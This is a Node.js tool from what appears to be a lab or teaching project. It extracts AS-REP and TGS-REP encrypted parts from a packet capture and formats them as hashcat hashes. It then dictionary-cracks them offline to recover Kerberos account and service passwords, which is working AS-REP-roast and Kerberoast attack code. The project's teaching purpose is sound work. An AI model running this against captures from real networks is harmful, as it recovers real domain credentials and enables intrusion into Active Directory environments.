// Offline crack of a roastable blob pulled straight from a real capture — the evidence half of the
// AS-REP-roast and Kerberoast lessons. It finds the AS-REP (roast) or TGS-REP (Kerberoast) in the pcap,
// lifts the RC4-HMAC enc-part the attacker would copy out, formats it the way hashcat prints it, and
// runs a wordlist against it with the pure-JS verifier in kcrypt.mjs. No external cracker needed.
//
//   node tools/pcap2lesson/crack.mjs <captureName> <asrep|kerberoast> <target> <wordlist>
//     asrep      target = the account's sAMAccountName (its AS-REP enc-part is locked with the user's key)
//     kerberoast target = a substring of the SPN (the service ticket's enc-part is locked with the service key)
//
// Writes captures/<name>/crack.json with the non-secret result (etype, format, guesses, time, key usage,
// cracked yes/no) for the lesson to quote. The recovered password is printed to the console only; it is
// never written to any file, so nothing here lands a credential in the repo.
import { readFileSync, writeFileSync } from 'node:fs';
import { join, dirname } from 'node:path';
import { fileURLToPath } from 'node:url';
import { analyze } from './analyze.mjs';
import { crackOne } from './kcrypt.mjs';

const root = join(dirname(fileURLToPath(import.meta.url)), '..', '..');
const [name, attack, target, wordlistPath] = process.argv.slice(2);
if (!name || !attack || !target || !wordlistPath) {
  console.error('usage: crack.mjs <captureName> <asrep|kerberoast> <target> <wordlist>'); process.exit(1);
}
const capDir = join(root, 'captures', name);
const pcap = join(capDir, 'ws01.pcapng');

const SPEC = {
  asrep: { msgType: 11, match: (m) => m.kerberos?.cname === target, cipher: 'kerberos.enc-part.cipher', etype: 'kerberos.enc-part.etype', realm: 'kerberos.crealm', format: '$krb5asrep$', who: (m) => m.kerberos.cname },
  kerberoast: { msgType: 13, match: (m) => (m.kerberos?.sname ?? '').toLowerCase().includes(target.toLowerCase()), cipher: 'kerberos.ticket.enc-part.cipher', etype: 'kerberos.ticket.enc-part.etype', realm: 'kerberos.ticket.realm', format: '$krb5tgs$', who: (m) => m.kerberos.sname },
}[attack];
if (!SPEC) { console.error(`unknown attack "${attack}" (asrep|kerberoast)`); process.exit(1); }

const { messages } = analyze(pcap);
const m = messages.find((x) => !x.error && x.kerberos?.msgType === SPEC.msgType && SPEC.match(x));
if (!m) { console.error(`no ${attack} reply for "${target}" in ${pcap}`); process.exit(1); }

const fieldVal = (path) => m.fields.find((f) => f.path === path);
const cF = fieldVal(SPEC.cipher), eF = fieldVal(SPEC.etype);
const etype = parseInt(eF.value, 10);
const etypeName = (eF.value.match(/\(([^)]+)\)/) ?? [, 'etype ' + etype])[1];
const realm = (fieldVal(SPEC.realm)?.value ?? 'CORP.LAB').toUpperCase();
const principal = SPEC.who(m);
const cipher = Buffer.from(m.bytes.subarray(cF.offset, cF.offset + cF.length));

if (etype !== 23) {
  console.error(`enc-part is etype ${etype} (${etypeName}); this cracker handles RC4-HMAC (23) only. Set the account to RC4 and re-capture.`);
  process.exit(2);
}

const checksum = cipher.subarray(0, 16).toString('hex');
const edata = cipher.subarray(16).toString('hex');
const hash = attack === 'asrep'
  ? `${SPEC.format}${etype}$${principal}@${realm}:${checksum}$${edata}`
  : `${SPEC.format}${etype}$*${principal}*$${checksum}$${edata}`;
console.log(`found ${attack === 'asrep' ? 'AS-REP' : 'TGS-REP'} for ${principal} (frame ${m.frame}), enc-part ${etypeName}, ${cipher.length} bytes`);
console.log(`hashcat (${attack === 'asrep' ? 'mode 18200' : 'mode 13100'}):\n${hash}\n`);

const words = readFileSync(wordlistPath, 'utf8').split(/\r?\n/).filter(Boolean);
const t0 = Date.now();
let cracked = null, guesses = 0, keyUsage = null;
for (const w of words) {
  guesses++;
  const u = crackOne(w, cipher);
  if (u !== null) { cracked = w; keyUsage = u; break; }
}
const ms = Date.now() - t0;

const result = {
  attack, principal, realm, etype, etypeName,
  format: `${SPEC.format}${etype}`.replace(/\$$/, ''),
  hashLen: cipher.length, wordlistSize: words.length,
  cracked: cracked !== null, guesses, ms, keyUsage,
};
writeFileSync(join(capDir, 'crack.json'), JSON.stringify(result, null, 1) + '\n');

if (cracked !== null) {
  console.log(`CRACKED in ${guesses}/${words.length} dictionary guesses (${ms} ms, RC4-HMAC key usage ${keyUsage}).`);
  console.log(`recovered password (console only, not written anywhere): ${cracked}`);
} else {
  console.log(`not cracked: the password is not in this ${words.length}-word list (${ms} ms).`);
}
console.log(`wrote ${join(capDir, 'crack.json')}`);
